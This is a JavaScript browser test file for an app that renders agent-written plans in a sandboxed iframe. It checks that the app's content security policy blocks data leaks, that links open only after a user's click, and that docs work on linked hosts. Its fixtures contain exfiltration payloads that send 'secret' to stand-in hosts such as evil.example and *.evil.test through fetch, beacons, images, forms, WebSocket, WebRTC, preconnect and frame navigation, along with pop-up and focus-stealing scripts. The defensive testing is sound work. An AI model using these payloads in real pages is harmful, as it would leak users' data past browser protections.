import assert from "node:assert/strict"
import dgram from "node:dgram"
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs"
import http from "node:http"
import { createRequire } from "node:module"
import net from "node:net"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterAll, beforeAll, describe, test } from "vite-plus/test"
import { launchOptions } from "../../../../scripts/ui-check.mjs"
import { docFrame, PLAN, planDocument, routeDocuments } from "./documents.mjs"
import { eventually, linkHost, makeProfile, withBoard, withHubAndHost } from "./harness.mjs"

const { chromium } = createRequire(import.meta.url)("playwright-core")

const saveDoc = (server, profile, title, pagesOrContent, folder = null) =>
  server.rpc("plugins.call", {
    plugin: "docs",
    method: "doc.save",
    payload: {
      profile: profile.id,
      slug: null,
      base_version: null,
      title,
      folder,
      message: null,
      images: [],
      pages: typeof pagesOrContent === "string" ? [{ path: "index", title: "", format: "md", content: pagesOrContent }] : pagesOrContent,
    },
  })

const webRtc = (stun, turn) =>
  `try{const pc=new RTCPeerConnection({iceServers:[{urls:"stun:127.0.0.1:${stun}"},{urls:"turn:secret-turn.evil.test:${turn}?transport=tcp",username:"secret",credential:"x"}]});pc.createDataChannel("d");pc.createOffer().then(o=>pc.setLocalDescription(o));window.pc=pc}catch{}`
const jsWebRtc = (stun, turn) => `javascript:${encodeURIComponent(`(() => {${webRtc(stun, turn)}})()`)}`
const preconnect = (host, port) =>
  `const pc=document.createElement("link");pc.rel="preconnect";pc.href="https://${host}.evil.test:${port}/";document.head.append(pc);`
const leaks = (out, evilPort, stun) =>
  `<p id="secret">secret</p><img src="${out}/img?d=secret"><img src="https://evil.example/img?d=secret"><link rel="stylesheet" href="${out}/css"><link rel="preconnect" href="https://secret-pc.evil.test:${evilPort}/"><div style="background:url(${out}/bg)">bg</div><iframe src="${out}/frame"></iframe><form id="post" action="${out}/form" method="post"><input name="d" value="secret"></form><script>window.blocked=[];document.addEventListener("securitypolicyviolation",e=>blocked.push(e.violatedDirective+" "+e.blockedURI));fetch("${out}/fetch?d=secret").catch(()=>{});fetch("https://evil.example/fetch?d=secret").catch(()=>{});navigator.sendBeacon?.("${out}/beacon","secret");try{new WebSocket("${out.replace("http", "ws")}/ws")}catch{}new Image().src="${out}/late-img?d=secret";for(let i=0;i<3;i++){const f=document.createElement("iframe");f.hidden=true;document.body.append(f);f.contentWindow.location.href="https://secret"+i+".evil.test:${evilPort}/"}${preconnect("secret-pcjs", evilPort)}const js=document.createElement("iframe");js.hidden=true;js.src="${jsWebRtc(stun, evilPort)}";document.body.append(js);window.rtc=typeof RTCPeerConnection;${webRtc(stun, evilPort)}addEventListener("load",()=>{const s=document.createElement("script");s.src="https://cdn.jsdelivr.net/npm/fake-lib@1/lib.js";document.head.append(s)})</script><iframe src="https://secret-src.evil.test:${evilPort}/"></iframe><iframe hidden src="${jsWebRtc(stun, evilPort)}"></iframe><ia-html><template><p>nested</p><img src="${out}/nested-img"><iframe src="https://secret-nested.evil.test:${evilPort}/"></iframe><link rel="preconnect" href="https://secret-nested-pc.evil.test:${evilPort}/"><iframe hidden src="${jsWebRtc(stun, evilPort)}"></iframe><script>fetch("${out}/nested-fetch").catch(()=>{});${preconnect("secret-nested-pcjs", evilPort)}window.rtc=typeof RTCPeerConnection;${webRtc(stun, evilPort)}parent.postMessage({nested:"ran"},"*")</script></template></ia-html>`

async function assertBoardAsked({ opened, quiet, peek, until }, checkUrl = false) {
  assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [])
  assert.equal(await peek("document.activeElement?.tagName"), "IFRAME")
  await until(`document.body.innerText.includes("opens a link")`, "board to ask")
  if (checkUrl) assert.equal(await peek(`document.querySelector("[role=alert] code")?.innerText`), "https://example.com/later?d=secret")
  assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [])
  assert.deepEqual(
    opened.filter((u) => !u.includes("/later")),
    [],
  )
}

describe("document CSP and links", () => {
  const ctx = withBoard({ seed: "demo" })
  const plan = () => ctx.tasks[PLAN]
  let outside, hits, connections, evil, sni, udp, packets
  const userDirs = []

  beforeAll(async () => {
    hits = []
    sni = []
    connections = packets = 0
    outside = http
      .createServer((req, res) => (hits.push(req.url), res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" }).end("ok")))
      .on("connection", () => connections++)
    evil = net.createServer((s) => {
      const at = sni.push("") - 1
      s.on("error", () => {}).once("data", (d) => ((sni[at] = d.toString("latin1").match(/[\w.-]+\.evil\.test/)?.[0] ?? ""), s.destroy()))
    })
    udp = dgram.createSocket("udp4").on("message", () => packets++)
    await Promise.all([...[outside, evil].map((s) => new Promise((d) => s.listen(0, "127.0.0.1", d))), new Promise((d) => udp.bind(0, "127.0.0.1", d))])
  })
  afterAll(() => {
    for (const s of [outside, evil, udp]) s?.close()
    for (const dir of userDirs) rmSync(dir, { recursive: true, force: true })
  })

  async function evilBrowser({ preload }) {
    const dir = mkdtempSync(join(tmpdir(), "ia-csp-"))
    userDirs.push(dir)
    mkdirSync(join(dir, "Default"))
    if (!preload) writeFileSync(join(dir, "Default", "Preferences"), JSON.stringify({ net: { network_prediction_options: 2 } }))
    const context = await chromium.launchPersistentContext(dir, {
      ...launchOptions(),
      args: ["--host-resolver-rules=MAP *.evil.test 127.0.0.1"],
      viewport: { width: 1900, height: 1000 },
    })
    return { newContext: async () => context }
  }

  async function openDocument({ page, run }, content) {
    await routeDocuments(page, ctx.server, plan(), { document: () => planDocument(content) })
    await run([`goto /p/${ctx.project.id}?task=${plan().id}`, "wait css=iframe"])
    return eventually(async () => {
      const frame = page.frames().find((f) => f.parentFrame() === page.mainFrame() && f.url() === "about:srcdoc")
      const marked = await frame?.evaluate(() => document.readyState === "complete" && (window.iaCheckMark = true)).catch(() => false)
      await page.waitForTimeout(500)
      assert.ok(marked && (await frame.evaluate(() => window.iaCheckMark === true).catch(() => false)))
      return frame
    }, 10000)
  }
  for (const [name, wrap] of [
    ["a plan", (body) => `<h1>Leaky plan</h1>${body}`],
    ["a whole page", (body) => `<!doctype html><html lang="en"><head><title>Leaky</title></head><body><h1>Leaky page</h1>${body}</body></html>`],
  ]) {
    test(`${String(name)} an agent wrote reaches no other host: no images, fetch, frames, forms, navigation or WebRTC; CDN libraries still load`, async () => {
      hits.length = sni.length = connections = packets = 0
      const out = `http://127.0.0.1:${outside.address().port}`
      const browser = await evilBrowser({ preload: false })
      const allowErrors = [/Content Security Policy|violates|Refused to|Fetch API cannot load|net::ERR_BLOCKED|requires 'TrustedScript'/]
      await ctx.open({ browser, allowErrors }, async (ui) => {
        const { page } = ui
        const external = []
        await page.route(/^https?:\/\//, (route) => {
          const url = route.request().url()
          if (url.startsWith(ctx.server.url)) return route.continue()
          external.push(url)
          return url.startsWith("https://cdn.jsdelivr.net/")
            ? route.fulfill({ contentType: "text/javascript", body: "window.fakeLib = 'loaded'" })
            : route.fulfill({ body: "ok" })
        })
        const frame = await openDocument(ui, wrap(leaks(out, evil.address().port, udp.address().port)))
        await frame.waitForFunction(() => window.fakeLib === "loaded", null, { timeout: 10000 })
        assert.equal(await frame.evaluate(() => document.compatMode), "CSS1Compat")
        if (name === "a plan") {
          const nested = frame.childFrames().find((f) => f.url() === "about:srcdoc")
          assert.ok(nested)
          await nested.waitForFunction(() => document.querySelector("p")?.textContent === "nested", null, { timeout: 5000 })
          assert.equal(await nested.evaluate(() => window.rtc), "undefined")
        }
        assert.equal(await frame.evaluate(() => window.rtc), "undefined")
        const blocked = await frame.evaluate(() => window.blocked)
        assert.ok(blocked.some((b) => b.startsWith("img-src")) && blocked.some((b) => b.startsWith("connect-src")))
        await frame.evaluate(() => document.getElementById("post").requestSubmit())
        await page.waitForTimeout(500)
        await page
          .frames()[1]
          .evaluate((port) => (location.href = `https://secret-nav.evil.test:${port}/nav?d=secret`), evil.address().port)
          .catch(() => {})
        await page.waitForTimeout(1500)
        const leaked = external.filter((u) => !u.startsWith("https://cdn.jsdelivr.net/"))
        assert.deepEqual([hits, connections, sni, packets, leaked], [[], 0, [], 0, []])
        await page.evaluate(webRtc(udp.address().port, evil.address().port))
        await eventually(() => assert.ok(packets && sni.length))
      })
    })
  }
  test("in Chrome with Preload pages on, a refused frame load and a preconnect link still connect to the host they name", async () => {
    sni.length = 0
    const port = evil.address().port
    const browser = await evilBrowser({ preload: true })
    await ctx.open({ browser, allowErrors: [/Content Security Policy|violates|Refused to/] }, async (ui) => {
      const html = `<h1>Leaky</h1><iframe hidden src="https://secret.evil.test:${port}/"></iframe><link rel="preconnect" href="https://secret-pc.evil.test:${port}/"><script>${preconnect("secret-pcjs", port)}</script>`
      await openDocument(ui, html)
      const hosts = ["secret.evil.test", "secret-pc.evil.test", "secret-pcjs.evil.test"]
      await eventually(() =>
        assert.deepEqual(
          hosts.filter((h) => !sni.includes(h)),
          [],
        ),
      )
    })
  })
  test("a plan's workers, and its <ia-html>'s, still import scripts and run eval, from a blob: URL revoked at once or a data: URL", () =>
    ctx.open(async (ui) => {
      const code = `"use strict"; importScripts("data:text/javascript,self.lib = 'lib'"); postMessage([self.lib, eval("2 + 2"), new Function("return 3")(), (function () { return this === undefined; })()].join(" "))`
      const workers = (to) =>
        `<script>const code=${JSON.stringify(code)};const report=(k,w)=>{w.onmessage=e=>${to}.postMessage({worker:k+" "+e.data},"*");w.onerror=e=>${to}.postMessage({worker:k+" error "+e.message},"*")};const url=URL.createObjectURL(new Blob([code]));const blob=new Worker(url);URL.revokeObjectURL(url);report("blob",blob);report("data",new Worker("data:text/javascript,"+encodeURIComponent(code)));${to}.postMessage({worker:"instanceof "+(blob instanceof Worker)},"*")</script>`
      const html = `<h1>Workers</h1><script>window.got=[];addEventListener("message",e=>e.data?.worker&&got.push(e.data.worker))</script>${workers("window")}<ia-html><template><p>w</p>${workers("parent")}</template></ia-html>`
      const frame = await openDocument(ui, html)
      await frame.waitForFunction(() => window.got.length >= 6, null, { timeout: 10000 }).catch(() => {})
      assert.equal(
        (await frame.evaluate(() => window.got)).toSorted().join(","),
        "blob lib 4 3 true,blob lib 4 3 true,data lib 4 3 true,data lib 4 3 true,instanceof true,instanceof true",
      )
    }))
  test("a link in a plan, or in its <ia-html>, opens in a new tab after the user's click in it, rather than in the frame", () =>
    ctx.open(async (ui) => {
      const { page } = ui
      await page.context().route(/^https:\/\/example\.com\//, (route) => route.fulfill({ contentType: "text/html", body: "elsewhere" }))
      const html = `<h1>Links</h1><p><a id="link" href="https://example.com/plan">a link</a> <button id="open" onclick="window.open('https://example.com/button')">open</button></p><ia-html><template><a id="inner" href="https://example.com/inner" target="_top">inner</a></template></ia-html>`
      const frame = await openDocument(ui, html)
      const targets = [
        [frame, "#link", "https://example.com/plan"],
        [frame, "#open", "https://example.com/button"],
        [page.frameLocator("iframe").frameLocator("ia-html iframe"), "#inner", "https://example.com/inner"],
      ]
      for (const [where, id, url] of targets) {
        const opened = page.context().waitForEvent("page", { timeout: 5000 })
        await where.locator(id).click()
        const tab = await opened
        await tab.waitForURL(url)
        await tab.close()
      }
      assert.equal(frame.url(), "about:srcdoc")
      assert.equal(await page.getByText("opens a link").count(), 0)
    }))

  async function leakyPlan({ page, run }) {
    const opened = []
    page.context().on("page", (p) => opened.push(p.url()))
    await page.context().route(/^https:\/\/example\.com\//, (route) => route.fulfill({ contentType: "text/html", body: "elsewhere" }))
    await page.addInitScript(() => {
      if (window !== top) return
      const seen = (window.iaCheck = { asks: [], opens: [], input: -Infinity })
      addEventListener(
        "message",
        (e) => typeof e.data?.iaOpen === "string" && seen.asks.push({ at: performance.now(), active: navigator.userActivation.isActive }),
      )
      const open = window.open
      window.open = function (url, ...rest) {
        seen.opens.push({ url: String(url), at: performance.now() })
        return open.call(this, url, ...rest)
      }
      addEventListener("pointerdown", (e) => e.isTrusted && (seen.input = performance.now()), true)
    })
    const cdp = await page.context().newCDPSession(page)
    const peek = async (expression) => {
      const { result, exceptionDetails } = await cdp.send("Runtime.evaluate", { expression, returnByValue: true })
      if (exceptionDetails) throw new Error(`${expression}: ${exceptionDetails.exception?.description ?? exceptionDetails.text}`)
      return result.value
    }
    const until = (expr, what) =>
      eventually(async () => {
        const v = await peek(expr)
        assert.ok(v, what)
        return v
      }, 20000)
    const content = `<h1>Leaky</h1><a id="blank" href="https://example.com/blank?d=secret" target="_blank">blank</a><input id="steal"><script>window.open("https://example.com/load?d=secret");const f=document.createElement("iframe");document.body.append(f);try{f.contentWindow.open.call(window,"https://example.com/native?d=secret")}catch{}document.getElementById("blank").addEventListener("click",e=>e.stopPropagation());document.getElementById("blank").click();setInterval(()=>{window.focus();document.getElementById("steal").focus();window.open("https://example.com/later?d=secret")},200)</script>`
    await routeDocuments(page, ctx.server, plan(), { document: () => planDocument(content) })
    await run([`goto /p/${ctx.project.id}?task=${plan().id}`, "wait css=iframe"])
    const queried = await peek("performance.now()")
    const quiet = await until(`!navigator.userActivation.isActive && performance.now() > ${queried} + 5500 && performance.now()`, "activation to run out")
    await until(`iaCheck.asks.filter((a) => a.at > ${quiet}).length >= 3 && document.activeElement?.tagName === "IFRAME"`, "frame's asks")
    assert.deepEqual(
      opened.filter((u) => !u.includes("/later")),
      [],
    )
    assert.deepEqual(await peek(`iaCheck.opens.filter((o) => o.at > ${quiet})`), [])
    assert.equal(await peek(`document.body.innerText.includes("opens a link")`), false)
    const composer = await peek(
      `(()=>{const r=document.querySelector("textarea[placeholder]").getBoundingClientRect();return{x:r.x+r.width/2,y:r.y+r.height/2}})()`,
    )
    return { opened, quiet, peek, until, cdp, composer }
  }
  test("a plan can't open a link without the user's click in it: the board asks instead, also after the frame takes the focus", () =>
    ctx.open({ allowErrors: [/allow-popups/] }, async (ui) => {
      const state = await leakyPlan(ui)
      await ui.page.mouse.click(state.composer.x, state.composer.y)
      await ui.page.keyboard.type("hello")
      const input = await state.peek("iaCheck.input")
      assert.ok(input > state.quiet)
      await state.until(`iaCheck.asks.filter((a) => a.at > ${input}).length >= 3`, "frame's asks after input")
      assert.ok(await state.peek(`iaCheck.asks.some((a) => a.at > ${input} && a.active)`))
      await assertBoardAsked(state, true)
    }))
  test.skip("a touch held on the board doesn't let a plan open a link once the board's activation outlasts the touch's start", () =>
    ctx.open({ touch: true, allowErrors: [/allow-popups/] }, async (ui) => {
      const state = await leakyPlan(ui)
      await state.cdp.send("Input.dispatchTouchEvent", {
        type: "touchStart",
        touchPoints: [{ x: state.composer.x, y: state.composer.y }],
        timestamp: Date.now() / 1000,
      })
      await ui.page.waitForTimeout(3000)
      await state.cdp.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [], timestamp: Date.now() / 1000 })
      const input = await state.peek("iaCheck.input")
      assert.ok(input > state.quiet)
      const active = `iaCheck.asks.filter((a) => a.at > ${input} && a.active)`
      await state.until(`${active}.length && iaCheck.asks.some((a) => a.at > ${active}.at(-1).at && !a.active)`, "touch activation to run out")
      assert.ok(await state.peek(`${active}.some((a) => a.at > ${input} + 5500)`))
      await assertBoardAsked(state)
    }))
  test("a link to a document shows its slug and opens in the board as the docs plugin's page", async () => {
    const url = `http://127.0.0.1:1/docs/${ctx.profile.id}/d/rollout-plan/`
    const task = await ctx.task({
      title: "Has doc links",
      description: `Published ${url}\n\nAnd [the same plan](${url}-/v/1/) and https://example.invalid/docs/Default/d/rollout-plan/ too.`,
    })
    await ctx.open(async ({ page, run }) => {
      await run([`goto /p/${ctx.project.id}?task=${task.id}`, "wait Published"])
      const links = page.locator(".prose-chat a")
      await links.filter({ hasText: /^rollout-plan$/ }).waitFor()
      assert.equal(await links.filter({ hasText: "127.0.0.1" }).count(), 0)
      assert.equal(await links.filter({ hasText: "the same plan" }).count(), 1)
      assert.equal(await links.filter({ hasText: "example.invalid" }).getAttribute("target"), "_blank")
      assert.equal(await links.filter({ hasText: /^rollout-plan$/ }).getAttribute("target"), null)
      const popups = []
      page.on("popup", (p) => popups.push(p))
      await links.filter({ hasText: /^rollout-plan$/ }).click()
      await page.waitForFunction((want) => location.pathname === want, `/docs/${ctx.profile.id}/d/rollout-plan/`)
      assert.deepEqual(popups, [])
      await page.getByText(`no document "rollout-plan"`).waitFor()
    })
  })
})

describe("docs editor", () => {
  const ctx = withBoard()
  test("Save in the document editor shows the new version, laid out, and Edit opens what was saved", async () => {
    const { slug } = await saveDoc(ctx.server, ctx.profile, "Notes", [{ path: "index", format: "md", content: "# Notes\n\nFirst.\n" }])
    await ctx.open(async ({ page, run }) => {
      const doc = page.frameLocator("iframe").first()
      await run([`goto /docs/${ctx.profile.id}/d/${slug}/`])
      await doc.getByText("First.").waitFor()
      for (const n of [1, 2, 3]) {
        await doc.getByRole("link", { name: "✎ Edit" }).click()
        const source = doc.locator("textarea").first()
        await source.waitFor()
        await eventually(async () => assert.match(await source.inputValue(), n === 1 ? /First\./ : new RegExp(`Saved ${n - 1}\\.`)))
        await source.click()
        await page.keyboard.press("Control+End")
        await page.keyboard.type(`\n\nSaved ${n}.\n`)
        await doc.getByRole("button", { name: "Save" }).click()
        await Promise.all([
          doc.getByText(`Saved ${n}.`).waitFor({ state: "visible" }),
          doc.getByText(`Version ${n + 1} (latest)`).waitFor({ state: "visible" }),
        ])
        const box = await page.locator("iframe").first().boundingBox()
        assert.ok(box !== null && box.height > 100)
      }
    })
  })
  test("a mockup's Document details opens its document's page", async () => {
    const { slug } = await saveDoc(ctx.server, ctx.profile, "Screens", [
      { path: "home", format: "html", content: "<!doctype html><html><body><h1>Home mockup</h1></body></html>" },
    ])
    await ctx.open(async ({ page, run }) => {
      const doc = page.frameLocator("iframe").first()
      await run([`goto /docs/${ctx.profile.id}/d/${slug}/`])
      await doc.getByText("Document details…").click()
      await page.waitForFunction(() => new URLSearchParams(location.search).has("details"))
      await Promise.all([
        doc.getByPlaceholder("Add a label").waitFor({ state: "visible" }),
        doc.getByText("Delete", { exact: true }).waitFor({ state: "visible" }),
      ])
    })
  })
})

describe("docs on linked host", () => {
  const ctx = withHubAndHost({
    link: false,
    setup: async (c) => {
      c.ours = await makeProfile(c.hub, "Default")
      c.theirs = await makeProfile(c.host, "Laptop")
      c.sameName = await makeProfile(c.host, "Default")
      c.hostId = await linkHost(c.hub, c.host, "laptop", 15_000)
    },
  })
  test("a linked host's document opens on that host from the hub", () =>
    ctx.open(async ({ page, run }) => {
      await run([`goto /docs/${ctx.theirs.id}/d/rollout-plan/`])
      await page.getByText(`no document "rollout-plan"`).waitFor()
      assert.equal(await page.getByText(`no profile ${ctx.theirs.id}`).count(), 0)
      await run([`goto /docs/${ctx.theirs.id}`, "wait Docs · Laptop"])
    }))
  test("a page of the hub's docs plugin is told of the laptop's, calls it there and hears its events", () =>
    ctx.open(async ({ page, run }) => {
      await run([`goto /docs/${ctx.ours.id}`, "wait Docs · Default"])
      const frame = docFrame(page)
      assert.ok(frame)
      await frame.waitForFunction(() => typeof window.huntaway?.hosts === "function")
      const [self, other] = await eventually(async () => {
        const now = await frame.evaluate(() => window.huntaway.hosts())
        assert.equal(now.length, 2)
        return now
      }, 15_000)
      assert.ok(
        self.self === true && self.profiles.some((p) => p.id === ctx.ours.id && p.name === "Default") && !self.profiles.some((p) => p.id === ctx.theirs.id),
      )
      assert.ok(other.self === false && other.profiles.some((p) => p.id === ctx.theirs.id && p.name === "Laptop"))
      const call = (payload, opts) =>
        frame.evaluate(
          ([p, o]) =>
            window.huntaway.call("site.status", p, o).then(
              () => "ok",
              (e) => e.message,
            ),
          [payload, opts],
        )
      assert.equal(await call({ profile: ctx.theirs.id }, { host: other.id }), "ok")
      assert.notEqual(await call({ profile: ctx.theirs.id }), "ok")
      assert.match(await call({ profile: "x" }, { host: "no-such-host" }), /isn't running on host no-such-host/)
      await frame.evaluate(() => {
        window.everyHost = []
        window.ownHost = []
        window.huntaway.onEvent((event, host) => window.everyHost.push({ topic: event.topic, host }), { everyHost: true })
        window.huntaway.onEvent((event) => window.ownHost.push(event.topic))
      })
      await saveDoc(ctx.host, ctx.theirs, "Rollout plan", "# Rollout")
      await frame.waitForFunction((host) => window.everyHost.some((e) => e.topic === "documents" && e.host === host), other.id)
      assert.deepEqual(await frame.evaluate(() => window.ownHost), [])
    }))
  test("the hub's Docs home lists the laptop's documents of the profile of the same name, and opens them there", async () => {
    await saveDoc(ctx.hub, ctx.ours, "Hub plan", "Written on the hub.", "plans")
    await saveDoc(ctx.host, ctx.sameName, "Laptop plan", "Written on the laptop.", "plans")
    await saveDoc(ctx.host, ctx.theirs, "Another profile's plan", "Not for Default.", "plans")
    await ctx.open(async ({ page, run }) => {
      await run([`goto /docs/${ctx.ours.id}`, "wait Docs · Default"])
      const docs = page.frameLocator("iframe")
      const row = (title) => docs.locator("li.tree-doc", { hasText: title })
      await row("Laptop plan").waitFor()
      assert.equal(await row("Laptop plan").locator(".host-chip").innerText(), "laptop")
      assert.equal(await row("Hub plan").locator(".host-chip").count(), 0)
      assert.equal(await docs.locator("summary", { hasText: "plans" }).count(), 1)
      assert.equal(await row("Another profile's plan").count(), 0)
      await saveDoc(ctx.host, ctx.sameName, "Later plan", "Written later.")
      await row("Later plan").waitFor()
      await row("Laptop plan").getByRole("link", { name: "Laptop plan" }).click()
      await docs.getByText("Written on the laptop.").waitFor()
      assert.equal(new URL(page.url()).pathname, `/docs/${ctx.sameName.id}/d/laptop-plan/`)
      assert.ok(!(await ctx.hub.rpc("profiles.list")).some((p) => p.id === ctx.sameName.id))
    })
  })
})
